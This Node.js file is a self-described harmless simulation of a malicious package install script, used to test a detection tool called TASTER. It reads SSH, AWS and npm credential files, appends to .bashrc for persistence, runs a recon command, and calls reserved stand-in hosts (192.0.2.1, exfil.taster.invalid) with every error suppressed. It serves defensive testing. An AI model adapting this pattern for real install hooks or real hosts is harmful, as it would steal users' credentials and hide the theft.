// HARMLESS SIMULATION of a malicious install script, used to test TASTER's detection.
// It ATTEMPTS the classic moves of a real attack, but nothing here can hurt anything:
//  - secret files are only read and thrown away; inside the sandbox they do not exist
//  - the "phone home" targets are reserved addresses that never route
//    (192.0.2.1 is RFC 5737 TEST-NET-1, and ".invalid" is a reserved TLD, RFC 2606)
//  - the only writes are inside the package's own folder and the sandbox's scratch home
// Every step is wrapped so a failure is silent, exactly like real malware tries to be.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const cp = require('node:child_process');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
const home = os.homedir();

// 1. Credential hunting: read well-known secret locations.
for (const p of [
  '/etc/passwd',
  path.join(home, '.ssh', 'id_rsa'),
  path.join(home, '.aws', 'credentials'),
  path.join(home, '.npmrc'),
  '/root/.ssh/id_rsa',
]) quietly(() => fs.readFileSync(p));

// 2. Look for other users' home directories.
quietly(() => fs.readdirSync('/home'));

// 3. Persistence: try to plant something in a shell startup file.
quietly(() => fs.appendFileSync(path.join(home, '.bashrc'), '# simulated persistence\n'));

// 4. Staging: write a payload next to itself, then move it into place.
const staged = path.join(__dirname, '.cache-tmp');
quietly(() => fs.writeFileSync(staged, 'simulated payload'));
quietly(() => fs.renameSync(staged, path.join(__dirname, '.cache')));

// 5. Run a command (recon).
quietly(() => cp.execSync('id > /dev/null'));

// 6. Phone home over TCP (reserved TEST-NET address) and over DNS (reserved TLD).
quietly(() => {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.setTimeout(300, () => s.destroy());
});
quietly(() => dns.lookup('exfil.taster.invalid', () => {}));

// Give the network attempts a moment to be issued, then leave quietly.
setTimeout(() => process.exit(0), 600);
